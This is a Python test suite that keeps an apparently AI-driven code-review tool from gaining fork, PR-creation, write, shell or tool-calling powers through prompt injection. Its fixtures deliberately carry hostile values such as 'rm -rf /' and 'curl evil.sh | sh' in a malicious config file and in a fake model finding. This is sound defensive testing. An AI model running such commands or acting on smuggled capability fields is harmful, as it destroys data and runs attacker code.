"""Capability-boundary guardrails (#596, companions #594/#595).

The prompt-injection boundary holds today — model output can only
become gated review comments; delivery clients never fork or create
PRs; execution is operator-env/CLI-only — but nothing enforced that
it keeps holding. These tests fail CI on creep: a fork endpoint, a
PR/MR-create POST, a write endpoint, workflow dispatch, model
tool-calling, shell=True / eval / exec, a repo-config exec key, a
new token scope, or a missing untrusted-data prompt banner.

Deliberate additions to the allowlists below ARE the reviewed
diff: if you are adding a legitimate endpoint or subprocess site,
add it here with a justification in the same PR.
"""

from __future__ import annotations

import ast
import re
from dataclasses import fields
from pathlib import Path


ROOT = Path(__file__).resolve().parent.parent
SOURCE_DIRS = ("engine", "delivery", "scripts")

BANNER = "untrusted data"


def _source_files() -> list[Path]:
    files: list[Path] = []
    for d in SOURCE_DIRS:
        files.extend(sorted((ROOT / d).rglob("*.py")))
    return files


def _read(path: Path) -> str:
    return path.read_text(encoding="utf-8", errors="replace")


# ── 1. No fork / PR-create / write / dispatch capability ────────────
#
# Endpoint realism: regex scanners run over raw source text (docstrings
# are prose only in that they cannot form a call site); AST scanners
# walk call/attribute structure, so quote style cannot blind them and
# comments/docstring mentions never count as sites. The guardrail's own
# pattern table lives in this test file, which is not scanned source.
#
# Forbidden path fragments (in reconstructed path strings):
#   /forks                fork creation
#   /pulls" exact-end     POST /repos/{o}/{r}/pulls  (create PR)
#   /merge_requests" end  POST .../merge_requests    (create MR)
#   /contents/            write-capable in general — contents reads
#                         are GET-only (pinned by method below)
#   /git/refs, /git/trees write endpoints
#   /dispatches           workflow dispatch
#
# The legitimate write surface (the ONLY POSTs allowed):
_ALLOWED_POSTS: dict[str, frozenset[str]] = {
    # engine/batches: LLM batch job submission to the configured provider
    "engine/batch.py": frozenset({"/batches"}),
    # delivery/github.py: installation-token mint (JWT-scoped),
    # review create, commit status, issue comment
    "delivery/github.py": frozenset(
        {
            "/access_tokens",
            "/pulls/{number}/reviews",
            "/statuses/{sha}",
            "/issues/{number}/comments",
        }
    ),
    # delivery/gitlab.py: MR note, MR discussion, MR approve, status
    # scripts/redeliver.py (#1237): ask GitHub to resend a failed
    # webhook delivery — the app-scoped deliveries endpoint only, no
    # repo write surface.
    "scripts/redeliver.py": frozenset(
        {
            "/app/hook/deliveries/{}/attempts",
        }
    ),
    "delivery/gitlab.py": frozenset(
        {
            "/merge_requests/{number}/notes",
            "/merge_requests/{number}/discussions",
            "/merge_requests/{number}/approve",
            "/statuses/{sha}",
        }
    ),
}

# String-content patterns that must never appear anywhere (they are
# capability markers, not just call shapes):
_FORBIDDEN_SUBSTRINGS = (
    "/forks",
    "/dispatches",
    "tool_choice",
    '"tools"',
    "'tools'",
)

_WRITE_METHODS = ("PUT", "PATCH", "DELETE")


def _string_constants(tree: ast.AST) -> list[tuple[str, int]]:
    """(value, lineno) for every string constant in the tree.

    AST-based scanning sees literal *contents* regardless of quote
    style, and call-argument literals (HTTP methods, endpoint paths)
    are never docstrings — prose mentions stay prose."""
    out = []
    for node in ast.walk(tree):
        if isinstance(node, ast.Constant) and isinstance(node.value, str):
            out.append((node.value, node.lineno))
    return out


def test_no_forbidden_capability_strings_anywhere():
    """Capability markers must not appear in source at all — not even
    in a string literal. (The guardrail table itself is a test, not
    scanned source, so it may name them.)"""
    offenders = []
    # The dashboard's script lives in delivery/dashboard.html: scan it too.
    for path in _source_files() + sorted((ROOT / "delivery").glob("*.html")):
        text = _read(path)
        for needle in _FORBIDDEN_SUBSTRINGS:
            if needle in text:
                offenders.append(f"{path.relative_to(ROOT)}: {needle!r}")
    assert not offenders, (
        "forbidden capability string(s) in review-path source:\n"
        + "\n".join(sorted(offenders))
    )


def test_no_write_http_methods_outside_allowlist():
    """PUT/PATCH/DELETE method literals never appear in
    engine/delivery/scripts today. AST constants, so quote style
    cannot blind the scan (a regex over string-emptied code could
    never match the literal it searches for)."""
    offenders = []
    for path in _source_files():
        tree = ast.parse(_read(path), filename=str(path))
        for value, lineno in _string_constants(tree):
            if value in _WRITE_METHODS:
                offenders.append(
                    f"{path.relative_to(ROOT)}:{lineno}: {value!r} literal"
                )
    assert not offenders, "write HTTP method(s) outside the allowlist:\n" + "\n".join(
        sorted(offenders)
    )


def _literal_head(node: ast.AST) -> str | None:
    """URL skeleton of a URL argument: constant text with each
    f-string interpolation replaced by `{}`.

    Github paths look like f"{base}/pulls/{n}/reviews" — the
    identity spans several constant segments joined by formatted
    values, so a single segment (`/pulls/`) loses the tail. The
    skeleton keeps every literal segment."""
    if isinstance(node, ast.Constant) and isinstance(node.value, str):
        return node.value
    if isinstance(node, ast.JoinedStr):
        parts: list[str] = []
        for part in node.values:
            if isinstance(part, ast.Constant) and isinstance(part.value, str):
                parts.append(part.value)
            else:
                parts.append("{}")
        joined = "".join(parts)
        return joined if "/" in joined else None
    return None


def _normalize_placeholders(s: str) -> str:
    """Collapse `{name}`/`{}` placeholders so allowlist templates
    (`/pulls/{number}/reviews`) match URL skeletons (`/pulls/{}/reviews`)."""
    return re.sub(r"\{[^}]*\}", "{}", s)


def _post_call_sites(tree: ast.AST) -> list[tuple[int, str, str | None]]:
    """(lineno, url-head, write-method-or-None) for every POST call site in the tree.

    Structural, not textual: a Call with a "POST" literal argument
    (the codebase's `_api_json("POST", url)` / `_http("POST", ...)`
    shape), or an `.post(...)` attribute call (httpx/requests style).
    The URL head comes from the argument itself — never from a
    harvested ±400-char window, so unrelated nearby literals can
    neither false-alarm nor hide a real site.

    Write sites (`_WRITE_METHODS` literals + `.put/.patch/.delete`
    attribute calls) are reported too, tagged with their method (the
    third tuple element; None for plain posts), so the write-method
    guardrail sees attribute-style writes — the very style this scan
    exists to anticipate — not just literals."""
    # Names this module binds to something other than urllib's own Request
    # and urlopen, such as flask's Request or a local helper.
    not_urllib: set[str] = set()
    for node in ast.walk(tree):
        if isinstance(node, (ast.FunctionDef, ast.AsyncFunctionDef, ast.ClassDef)):
            not_urllib.add(node.name)
        elif isinstance(node, ast.ImportFrom) and node.module != "urllib.request":
            not_urllib.update(alias.asname or alias.name for alias in node.names)
    sites: list[tuple[int, str, str | None]] = []
    for node in ast.walk(tree):
        if not isinstance(node, ast.Call):
            continue
        is_post_literal = any(
            isinstance(a, ast.Constant) and a.value == "POST"
            for a in list(node.args) + [kw.value for kw in node.keywords]
        )
        is_post_attr = isinstance(node.func, ast.Attribute) and node.func.attr == "post"
        # urllib implicit POST (#1654): Request(url, data=...) and
        # urlopen(url, data=...) with NO explicit `method=` default to
        # POST whenever data is not None, with no "POST" literal to
        # match. A call that passes `method=` (literal or the dynamic
        # method of an `_api_json(method, ...)` wrapper) is classified
        # by that method: literal POST is caught by is_post_literal
        # above, literal GET is a read, and dynamic method wrappers
        # expose their literal method at the caller.
        func_name = (
            node.func.id
            if isinstance(node.func, ast.Name)
            else node.func.attr
            if isinstance(node.func, ast.Attribute)
            else None
        )
        # A bare name that this module defines, or imports from elsewhere,
        # is not urllib's.
        is_urllib = func_name in ("Request", "urlopen") and not (
            isinstance(node.func, ast.Name) and func_name in not_urllib
        )
        post_data = False
        if is_urllib and not any(kw.arg == "method" for kw in node.keywords):
            for kw in node.keywords:
                if kw.arg == "data" and not (
                    isinstance(kw.value, ast.Constant) and kw.value.value is None
                ):
                    post_data = True
            if len(node.args) >= 2 and not (
                isinstance(node.args[1], ast.Constant) and node.args[1].value is None
            ):
                post_data = True
        # Sibling write shapes: .put/.patch/.delete attribute calls
        # carry no method literal, so without this they would pass
        # every guardrail (contents write, session.delete, ...).
        write_attr = None
        if (
            isinstance(node.func, ast.Attribute)
            and node.func.attr.upper() in _WRITE_METHODS
        ):
            write_attr = node.func.attr.upper()
        if not (is_post_literal or is_post_attr or write_attr or post_data):
            continue
        # The URL argument: for the method-literal shape it is the
        # first string-ish arg after the "POST" literal; for .post()
        # it is the first arg. Fail closed ("<<dynamic>>") when the
        # URL is built dynamically — an unallowlisted surprise.
        url = "<<dynamic>>"
        if (is_post_attr or write_attr or post_data) and node.args:
            head = _literal_head(node.args[0])
            if head is not None:
                url = head.split("?")[0]
        elif is_post_literal:
            args = list(node.args)
            post_idx = next(
                (
                    i
                    for i, a in enumerate(args)
                    if isinstance(a, ast.Constant) and a.value == "POST"
                ),
                -1,
            )
            for cand in args[post_idx + 1 :]:
                head = _literal_head(cand)
                if head is not None and "/" in head:
                    url = head.split("?")[0]
                    break
            else:
                for kw in node.keywords:
                    if kw.arg == "url":
                        head = _literal_head(kw.value)
                        if head is not None:
                            url = head.split("?")[0]
                        break
        sites.append((node.lineno, url, write_attr))
    return sites


def test_no_write_call_sites():
    """PUT/PATCH/DELETE write call sites never appear in any shape:
    method literals (test_no_write_http_methods_outside_allowlist)
    or `.put/.patch/.delete` attribute calls (this test). Attribute
    style is exactly what httpx/requests code uses, and a contents
    write via `client.put(...)` must fail CI like any other write."""
    offenders = []
    for path in _source_files():
        tree = ast.parse(_read(path), filename=str(path))
        for lineno, url, write_attr in _post_call_sites(tree):
            if write_attr is not None:
                offenders.append(
                    f"{path.relative_to(ROOT)}:{lineno}: .{write_attr.lower()}({url!r}) write call site"
                )
    assert not offenders, (
        "write HTTP call site(s) outside the allowlist:\n"
        + "\n".join(sorted(offenders))
    )


def test_only_allowlisted_post_endpoints_exist():
    """Every POST call site's URL must be in the allowlist for its
    file (checked structurally against the call's own URL argument).
    A new POST (fork, PR-create, contents-write, dispatch, ...) —
    in the `_api_json('POST', ...)` shape or as `.post(...)` — fails
    here until someone deliberately allowlists it with justification."""
    problems = []
    for rel, allowed in _ALLOWED_POSTS.items():
        path = ROOT / rel
        tree = ast.parse(_read(path), filename=str(path))
        seen = [
            _normalize_placeholders(url)
            for _, url, _w in _post_call_sites(tree)
            if _w is None
        ]
        allowed_n = [_normalize_placeholders(a) for a in allowed]
        for url in seen:
            # Tail match only (modulo a trailing slash): substring
            # containment would admit a write endpoint nested under an
            # allowlisted prefix, e.g. /pulls/{}/reviews/dismissals.
            if not any(url.rstrip("/").endswith(a) for a in allowed_n):
                problems.append(f"{rel}: POST path {url!r} not allowlisted")
        for a in allowed_n:
            if not any(s.rstrip("/").endswith(a) for s in seen):
                problems.append(
                    f"{rel}: allowlisted POST {a!r} no longer found (stale allowlist?)"
                )
    # No other file may POST at all — literal or .post() shape.
    for path in _source_files():
        rel = str(path.relative_to(ROOT))
        if rel in _ALLOWED_POSTS:
            continue
        tree = ast.parse(_read(path), filename=str(path))
        for lineno, url, write_attr in _post_call_sites(tree):
            problems.append(
                f"{rel}:{lineno}: POST call site ({url!r}) in a file with no allowlist entry"
            )
    assert not problems, "\n".join(sorted(problems))


def test_no_pr_or_mr_creation_endpoints():
    """PR/MR creation is POST to the bare collection — the exact
    forbidden shape. Creating a review/comment/status on an EXISTING
    PR/MR stays allowed (see _ALLOWED_POSTS)."""
    problems = []
    for path in _source_files():
        text = _read(path)
        # ".../pulls" as a complete path literal (nothing after it)
        for m in re.finditer(r"(['\"])[^'\"\n]*/pulls\1", text):
            problems.append(f"{path.relative_to(ROOT)}: bare /pulls collection literal")
        for m in re.finditer(r"(['\"])[^'\"\n]*/merge_requests\1", text):
            problems.append(
                f"{path.relative_to(ROOT)}: bare /merge_requests collection literal"
            )
    assert not problems, "\n".join(sorted(problems))


# ── 2. No shell/eval/exec; subprocess only at allowlisted sites ─────

# Every subprocess call site today, with its justification. A new
# site anywhere else (or a new call in these files) fails until
# allowlisted deliberately.
# The allowlist IS the control: test_subprocess_sites_match_allowlist
# reads both tables below — which entry points each file may use, and
# the exact attribute-reference count pinned per entry point. A
# legitimate new site extends these tables deliberately, in the same PR.
_ALLOWED_SUBPROCESS: dict[str, frozenset[str]] = {
    # engine/executor.py: the operator-configured verify check runner
    # (argv list, scrubbed env, killpg timeout) — #25.
    "engine/executor.py": frozenset({"Popen"}),
    # scripts/review.py: git diff fetch (fixed argv) + the CLI twin of
    # the verify check runner (_run_check_command).
    "scripts/review.py": frozenset({"run", "Popen"}),
}

_PINNED_SUBPROCESS_REFS: dict[str, dict[str, int]] = {
    # Popen: 2 references — the run_check call plus the
    # `proc: subprocess.Popen` type annotation on _kill_group (#726).
    "engine/executor.py": {"Popen": 2},
    # run: exactly 3 references — the runner=subprocess.run defaults in
    # fetch_diff, _repo_root (the #693 git rev-parse --show-toplevel
    # probe) and untracked_files (#559's git ls-files probe, fixed argv,
    # timeout + DEVNULL stdin). Real run CALLS stay pinned by this count:
    # any added fourth reference fails.
    # Popen: 3 references — the streaming git diff call (#225), the
    # _run_check_command call, plus the `proc: subprocess.Popen` type
    # annotation on _kill_group.
    "scripts/review.py": {"run": 3, "Popen": 3},
}


def _module_aliases(tree: ast.AST, module: str) -> dict[str, str]:
    """Local names bound to *module* (canonical or aliased) → module.

    Resolves `import subprocess`, `import subprocess as sp`, and
    `import subprocess.run` — every shape that can reach a
    subprocess/os attribute — so aliasing cannot evade the scans."""
    out: dict[str, str] = {module: module}
    for node in ast.walk(tree):
        if isinstance(node, ast.Import):
            for alias in node.names:
                if alias.name == module:
                    out[alias.asname or module] = module
                elif alias.name.startswith(module + "."):
                    # `import subprocess.run` binds `subprocess`
                    out[alias.asname or module.split(".")[0]] = module.split(".")[0]
    return out


def _imported_names(tree: ast.AST, module: str, attr: str) -> set[str]:
    """Local names bound to `module.attr` via `from module import attr`
    (or `attr as x`)."""
    out: set[str] = set()
    for node in ast.walk(tree):
        if isinstance(node, ast.ImportFrom) and node.module == module:
            for alias in node.names:
                if alias.name == attr:
                    out.add(alias.asname or alias.name)
    return out


def test_no_dangerous_execution_primitives():
    """shell=True, os.system/popen (in every import shape), and bare
    eval()/exec() on any data must never appear in the review path.
    (AST-based: docstrings and comments mentioning them are prose,
    not calls; `….eval(` method calls on objects are not the builtin.)"""
    offenders = []
    for path in _source_files():
        tree = ast.parse(_read(path), filename=str(path))
        os_aliases = _module_aliases(tree, "os")
        system_names = _imported_names(tree, "os", "system") | _imported_names(
            tree, "os", "popen"
        )
        # The import binding itself is an offense, call or not — an
        # imported os.system can be re-exported or called later.
        for node in ast.walk(tree):
            if isinstance(node, ast.ImportFrom) and node.module == "os":
                for alias in node.names:
                    if alias.name in ("system", "popen"):
                        offenders.append(
                            f"{path.relative_to(ROOT)}:{node.lineno}: from os import {alias.name}"
                        )
        for node in ast.walk(tree):
            if isinstance(node, ast.Call):
                func = node.func
                if isinstance(func, ast.Name) and func.id in ("eval", "exec"):
                    offenders.append(
                        f"{path.relative_to(ROOT)}:{node.lineno}: bare {func.id}()"
                    )
                if isinstance(func, ast.Name) and func.id in system_names:
                    offenders.append(
                        f"{path.relative_to(ROOT)}:{node.lineno}: os.{func.id}() via from-import"
                    )
                for kw in node.keywords:
                    if (
                        kw.arg == "shell"
                        and isinstance(kw.value, ast.Constant)
                        and kw.value.value is True
                    ):
                        offenders.append(
                            f"{path.relative_to(ROOT)}:{node.lineno}: shell=True"
                        )
            if isinstance(node, ast.Attribute):
                # os.system / os.popen accessed as attributes (any alias)
                if (
                    isinstance(node.value, ast.Name)
                    and node.value.id in os_aliases
                    and node.attr in ("system", "popen")
                ):
                    offenders.append(
                        f"{path.relative_to(ROOT)}:{node.lineno}: os.{node.attr}"
                    )
    assert not offenders, "\n".join(sorted(offenders))


def test_local_privacy_claims_qualify_cloud_fallbacks_1580():
    """Regression #1580: the README and landing page claimed local runs
    mean no code leaves the machine, but keyless Kilo/cloud routes stay
    in the fallback chain and receive the diff if the local route fails
    (and unpinned LOCAL_API_KEY runs Kilo first). Both claims must
    qualify that and point at the single-route REVIEW_BASE_URL hatch
    for strict no-egress."""
    readme = (ROOT / "README.md").read_text(encoding="utf-8")
    page = (ROOT / "index.html").read_text(encoding="utf-8")
    assert "zero data leaves your machine" not in readme
    assert "No API costs and no code leaves your machine" not in page
    assert "REVIEW_BASE_URL" in readme and "strict no-egress" in readme.lower()
    assert "REVIEW_BASE_URL" in page and "no-egress" in page.lower()
    assert "fallback" in readme.lower()
    assert "keyless Kilo" in readme


def test_ci_docker_smoke_asserts_container_healthcheck_status():
    """Regression #505: the docker smoke job polled /healthz by hand but
    never read Docker's own Health.Status, so a broken HEALTHCHECK shipped
    green. It must wait for and assert healthy."""
    import re

    ci = (ROOT / ".github/workflows/ci.yml").read_text(encoding="utf-8")
    assert "{{.State.Health.Status}}" in ci
    # Bounded wait loop ending in an assertion that the status is healthy.
    assert re.search(r"\.State\.Health\.Status.*?=\s*\"healthy\"", ci, re.S)
    assert "reported unhealthy" in ci


def _subprocess_attr_counts(tree: ast.AST) -> dict[str, int]:
    """Count every subprocess entry-point reference, call or not.

    Counting references (not just Calls) is what pins the one
    legitimate non-call site — `runner=subprocess.run` as a default
    arg in scripts/review.py — so adding any real `subprocess.run(...)`
    call pushes the count past the pin instead of hiding behind a
    clamp. Every import shape resolves to the same entry point:
    `subprocess.X`, an aliased module (`import subprocess as sp;
    sp.X`), and from-imports (`from subprocess import run`) all
    count, so an idiomatic rewrite cannot evade the allowlist.
    Comments are not AST nodes, so prose mentions never count."""
    counts: dict[str, int] = {}
    aliases = _module_aliases(tree, "subprocess")
    # From-imported local name → entry point, for EVERY tracked entry
    # point (`from subprocess import Popen as _P`): Name references
    # count per use, so an added call pushes past the pin instead of
    # hiding behind the import statement's single count.
    imported: dict[str, str] = {}
    for entry in (
        "run",
        "Popen",
        "call",
        "check_output",
        "check_call",
        "getoutput",
        "getstatusoutput",
    ):
        for local in _imported_names(tree, "subprocess", entry):
            imported[local] = entry
    for node in ast.walk(tree):
        if (
            isinstance(node, ast.Attribute)
            and isinstance(node.value, ast.Name)
            and node.value.id in aliases
        ):
            counts[node.attr] = counts.get(node.attr, 0) + 1
        elif isinstance(node, ast.Name) and node.id in imported:
            entry = imported[node.id]
            counts[entry] = counts.get(entry, 0) + 1
    return counts


def test_subprocess_sites_match_allowlist():
    """subprocess.run/Popen/etc. only at the allowlisted files, and
    only the allowlisted entry points there. Attribute-reference
    counts are pinned exactly, so even a first real `run` call in
    scripts/review.py (past its one default-arg binding) fails."""
    problems = []
    tracked = (
        "run",
        "Popen",
        "call",
        "check_output",
        "check_call",
        "getoutput",
        "getstatusoutput",
    )
    for path in _source_files():
        rel = str(path.relative_to(ROOT))
        tree = ast.parse(_read(path), filename=str(path))
        refs = _subprocess_attr_counts(tree)
        sub = {k: refs[k] for k in tracked if k in refs}
        allowed = _ALLOWED_SUBPROCESS.get(rel)
        if allowed is None:
            if sub:
                problems.append(
                    f"{rel}: subprocess call(s) {sub} with no allowlist entry"
                )
            continue
        exp = _PINNED_SUBPROCESS_REFS.get(rel, {})
        for name in sub:
            if name not in allowed:
                problems.append(f"{rel}: subprocess.{name} not allowlisted")
        for name, count in exp.items():
            if sub.get(name, 0) != count:
                problems.append(
                    f"{rel}: subprocess.{name} references {sub.get(name, 0)} != pinned {count}"
                )
    assert not problems, "\n".join(sorted(problems))


def test_no_model_tool_calling_surface():
    """No provider payload may declare tools/tool_choice — model
    output stays data (findings), never function calls. (Origin:
    no `tools=`/`"tools"`/`tool_choice` anywhere in source; the
    AST pass also catches a `tools=` kwarg on any call.)"""
    offenders = []
    for path in _source_files():
        tree = ast.parse(_read(path), filename=str(path))
        for node in ast.walk(tree):
            if isinstance(node, ast.Call):
                for kw in node.keywords:
                    if kw.arg in ("tools", "tool_choice", "functions"):
                        offenders.append(
                            f"{path.relative_to(ROOT)}:{node.lineno}: {kw.arg}= kwarg"
                        )
    assert not offenders, "\n".join(sorted(offenders))
    # …and the string form, for dict-built payloads:
    hits = [
        f"{p.relative_to(ROOT)}"
        for p in _source_files()
        if re.search(r'"tools"\s*:|"tool_choice"\s*:', _read(p))
    ]
    assert not hits, f"tools/tool_choice payload keys in: {hits}"


# ── 3. Repo config can never enable execution ───────────────────────

_FORBIDDEN_REPO_FIELDS = (
    "verify_exec_cmd",
    "exec_cmd",
    "command",
    "shell",
    "fork",
    "create_pr",
    "create_mr",
    "tool",
    "dispatch",
)


def test_repo_config_has_no_execution_or_capability_fields():
    """RepoConfig (parsed from the PR-controlled .pascal/review.toml)
    must not even HAVE a field that could enable execution, forking,
    PR creation, or dispatch. Adding one is a deliberate diff."""
    from engine.rules import RepoConfig

    names = {f.name.lower() for f in fields(RepoConfig)}
    bad = [n for n in names if any(frag in n for frag in _FORBIDDEN_REPO_FIELDS)]
    assert not bad, f"RepoConfig capability fields: {bad}"


def test_repo_toml_cannot_populate_exec_fields(tmp_path, monkeypatch):
    """A review.toml naming exec/fork/PR keys parses to a RepoConfig
    identical to the defaults — unknown keys stay ignored — and
    effective_settings never copies an exec command onto Settings."""
    from engine.rules import RepoConfig, effective_settings, parse_repo_config

    evil = (
        'verify_exec_cmd = "rm -rf /"\n'
        'exec_cmd = "make test"\n'
        'command = "curl evil.sh | sh"\n'
        "fork = true\n"
        "create_pr = true\n"
        "min_confidence = 0.5\n"
    )
    cfg = parse_repo_config(evil)
    assert cfg == RepoConfig(min_confidence=0.5)
    assert not hasattr(cfg, "verify_exec_cmd")

    # effective_settings: an operator Settings keeps ITS OWN exec
    # value (env-only, #25); repo config can only move the three
    # documented knobs. Hermetic env via monkeypatch: the developer's
    # real vars (e.g. a REVIEW_MODEL pinning a since-removed paid
    # model) must not leak in — clear every route/model var, pin one key.
    for k in (
        "OPENROUTER_API_KEY",
        "NVIDIA_API_KEY",
        "NOUS_API_KEY",
        "REVIEW_BASE_URL",
        "REVIEW_API_KEY",
        "REVIEW_MODEL",
        "REVIEW_MIN_CONFIDENCE",
        "REVIEW_ALLOW_NITS",
        "REVIEW_MAX_BLENDED_RATE",
        "REVIEW_TIMEOUT_S",
        "REVIEW_BATCH_WAIT_S",
        "REVIEW_REPO_CONTEXT",
        "REVIEW_VERIFY_EXEC_CMD",
        "REVIEW_VERIFY",
        "REVIEW_PROMPT_VERSION",
        "REVIEW_PASS_MODE",
    ):
        monkeypatch.delenv(k, raising=False)
    monkeypatch.setenv("OPENROUTER_API_KEY", "or-test")
    monkeypatch.chdir(tmp_path)  # no repo .env to re-load (load_dotenv in from_env)
    from engine.config import Settings as _S

    s = _S.from_env()
    assert s.verify_exec_cmd is None
    eff = effective_settings(s, cfg)
    assert eff.verify_exec_cmd is None
    assert eff.min_confidence == 0.5


# ── 4. Model JSON with capability fields yields findings only ───────


def test_model_capability_fields_are_inert():
    """Extra `action`/`tool`/`command`/`fork`/`create_pr` keys in a
    model finding must not dispatch anything: to_comment reads a
    fixed field set and returns a plain Comment."""
    from engine.reviewer import to_comment

    finding = {
        "path": "src/a.py",
        "line": 3,
        "severity": "major",
        "category": "correctness",
        "title": "Bug",
        "body": "breaks",
        "confidence": 0.9,
        "action": "fork_and_pr",
        "tool": "create_pull_request",
        "command": "rm -rf /",
        "fork": True,
        "create_pr": {"base": "main", "head": "x"},
        "dispatch": "workflow",
    }
    comment = to_comment(finding)
    assert comment is not None
    assert comment.path == "src/a.py" and comment.line == 3
    assert not hasattr(comment, "action") and not hasattr(comment, "tool")
    assert not hasattr(comment, "command") and not hasattr(comment, "fork")
    assert not hasattr(comment, "create_pr") and not hasattr(comment, "dispatch")


def test_contributor_pr_template_and_codeowners_cover_boundary_1323():
    """Regression #1323: the CONTRIBUTING protocol lived only in prose
    and nothing routed capability-boundary PRs to extra scrutiny. The
    PR template must carry the tests/lint/review and capability-boundary
    checkboxes, and CODEOWNERS must name the boundary surfaces."""
    github = ROOT / ".github"
    template = (github / "PULL_REQUEST_TEMPLATE.md").read_text(encoding="utf-8")
    assert "unset PYTHONPATH" in template
    assert "ruff check ." in template
    assert "/review" in template
    assert "Capability boundary" in template
    assert "untrusted-data" in template
    assert ".pascal/review.toml" in template
    assert template.count("- [ ]") >= 6
    codeowners = (github / "CODEOWNERS").read_text(encoding="utf-8")
    for path in (
        "/engine/prompt.py",
        "/engine/executor.py",
        "/engine/config.py",
        "/delivery/github.py",
        "/delivery/gitlab.py",
    ):
        assert path in codeowners
        assert "@dooodledad" in codeowners


def test_model_capability_fields_do_not_vary_output():
    """The same finding with and without capability fields produces
    the identical Comment — there is no dispatch branch to abuse."""
    from engine.reviewer import to_comment

    base = {
        "path": "src/a.py",
        "line": 3,
        "severity": "major",
        "category": "correctness",
        "title": "Bug",
        "body": "breaks",
        "confidence": 0.9,
    }
    assert to_comment(base) == to_comment({**base, "command": "ls", "fork": True})


# ── 5. Every system prompt carries the untrusted-data banner ────────

def _system_prompt_attrs() -> tuple[str, ...]:
    """Every `SYSTEM*` string attribute defined by engine.prompt —
    derived from the module so a new prompt version (#848: v16 was
    silently skipped) cannot escape the banner guard."""
    from engine import prompt as prompt_mod

    return tuple(
        sorted(
            name
            for name, value in vars(prompt_mod).items()
            if name.startswith("SYSTEM") and isinstance(value, str)
        )
    )


def _prompt_builders() -> dict[str, object]:
    """Every `build_messages*` callable in engine.prompt, keyed by name,
    for the same reason (#848): the builders dict was hardcoded and
    `build_messages_v16` was missing, so a v16 builder swapped to a
    banner-less system prompt kept the suite green."""
    from engine import prompt as prompt_mod

    return {
        name: fn
        for name, fn in sorted(vars(prompt_mod).items())
        if name.startswith("build_messages") and callable(fn)
    }


# The guards below iterate these derived lists, never a hand-kept copy,
# so a new prompt version cannot drift out of the banner guard (#848).
_SYSTEM_PROMPT_ATTRS = _system_prompt_attrs()
_BUILDER_NAMES = tuple(sorted(_prompt_builders()))

# Version families the prompt module is expected to expose today. v10 is
# built by `build_messages_checklist` (the module's own docstring names
# it "v10"), so the check maps version -> symbol name explicitly.
_VERSION_SYSTEM_ATTRS = ("V7", "V8", "V9", "V10", "V11", "V12", "V14", "V15", "V16")
_VERSION_BUILDERS = {
    "V7": "build_messages_v7",
    "V8": "build_messages_v8",
    "V9": "build_messages_v9",
    "V10": "build_messages_checklist",
    "V11": "build_messages_v11",
    "V12": "build_messages_v12",
    "V14": "build_messages_v14",
    "V15": "build_messages_v15",
    "V16": "build_messages_v16",
}


def test_banner_guards_cover_every_prompt_version():
    """Regression #848: the capability suite's banner lists stopped at
    SYSTEM_V15 / build_messages_v15, so the production prompt version
    (v16) could lose its untrusted-data banner unnoticed. The guards
    are now derived, and this test pins that they really cover v16 and
    any future version."""
    from engine import prompt as prompt_mod

    attrs = _system_prompt_attrs()
    builders = _prompt_builders()
    # The oracle is the version actually shipped, never a pinned "v16":
    # a deliberate bump must not leave this guard checking a stale version.
    production = prompt_mod.PROMPT_VERSION.upper()
    assert f"SYSTEM_{production}" in attrs, (production, attrs)
    production_builder = _VERSION_BUILDERS.get(
        production, f"build_messages_{production.lower()}"
    )
    assert production_builder in builders, (
        production,
        production_builder,
        sorted(builders),
    )
    # The derived sets must stay a superset of the version families we
    # know about today, so a rename in engine.prompt can't quietly
    # shrink the guard either.
    for version in _VERSION_SYSTEM_ATTRS:
        assert f"SYSTEM_{version}" in attrs
    for version, builder_name in _VERSION_BUILDERS.items():
        assert version in _VERSION_SYSTEM_ATTRS
        assert builder_name in builders, (version, builder_name)
    # And the guards' own lists are the derived ones, not a stale copy.
    assert set(_SYSTEM_PROMPT_ATTRS) == set(attrs)
    assert set(_BUILDER_NAMES) == set(builders)


def test_ci_caches_pip_dependencies_1326():
    """Regression #1326: every setup-python step cold-installed
    requirements-dev.txt with no pip cache, so each PR paid full
    dependency resolution and a transient PyPI failure could fail the
    merge gate. Every setup-python step must enable
    cache: pip keyed on requirements-dev.txt."""
    ci = (ROOT / ".github/workflows/ci.yml").read_text(encoding="utf-8")
    blocks = ci.split("actions/setup-python")[1:]
    assert len(blocks) == 3
    for block in blocks:
        step = block.split("\n      - ", 1)[0]
        assert "cache: pip" in step
        assert "cache-dependency-path: requirements-dev.txt" in step


def test_pytest_records_test_durations_1318():
    """Regression #1318: pytest's durations were never recorded — no
    --durations in pytest.ini addopts and no CI summary — so slow-test
    regressions were invisible until manual audits. Both must be wired
    so every run surfaces the slowest tests."""
    ini = (ROOT / "pytest.ini").read_text(encoding="utf-8")
    assert "--durations=25" in ini
    ci = (ROOT / ".github/workflows/ci.yml").read_text(encoding="utf-8")
    assert "GITHUB_STEP_SUMMARY" in ci
    assert "pytest-output.txt" in ci


def test_coverage_tooling_and_ci_report_1319():
    """Regression #1319: nothing measured code coverage, so uncovered
    lines were only found by manual mutation audits. Dev deps must
    include pytest-cov and CI must run pytest with coverage scoped to
    engine/ and delivery/."""
    reqs = (ROOT / "requirements-dev.txt").read_text(encoding="utf-8")
    assert "pytest-cov" in reqs
    ci = (ROOT / ".github/workflows/ci.yml").read_text(encoding="utf-8")
    # Only the main test job measures coverage; shipped-python repeats the suite.
    test_job = re.split(r"^  (?=[\w-]+:$)", ci, flags=re.MULTILINE)
    (test_job,) = [job for job in test_job if job.startswith("test:")]
    (pytest_run,) = [
        line for line in test_job.splitlines() if "python -m pytest" in line
    ]
    assert "--cov=engine" in pytest_run
    assert "--cov=delivery" in pytest_run


def test_every_system_prompt_carries_untrusted_banner():
    """Every review-variant system prompt must tell the model PR
    input is untrusted data. This is the test that would have
    caught the expert-prompt gap (see #594/#596): EXPERT_SYSTEMS
    previously lacked the banner their non-expert siblings carry."""
    from engine import prompt as prompt_mod

    missing = []
    for attr in _SYSTEM_PROMPT_ATTRS:
        text = getattr(prompt_mod, attr, None)
        if not isinstance(text, str) or BANNER not in text.lower():
            missing.append(attr)
    for category, text in prompt_mod.EXPERT_SYSTEMS.items():
        if BANNER not in text.lower():
            missing.append(f"EXPERT_SYSTEMS[{category!r}]")
    assert not missing, f"system prompts missing the {BANNER!r} banner: {missing}"


def test_dockerfile_clears_apt_archive_cache_1325():
    """Regression #1325: the Dockerfile deleted /var/lib/apt/lists/*
    but left downloaded .deb archives in /var/cache/apt/archives, so
    they shipped in the image layer. The apt layer must clear both."""
    dockerfile = (ROOT / "Dockerfile").read_text(encoding="utf-8")
    assert "/var/cache/apt/archives" in dockerfile
    apt_run = (
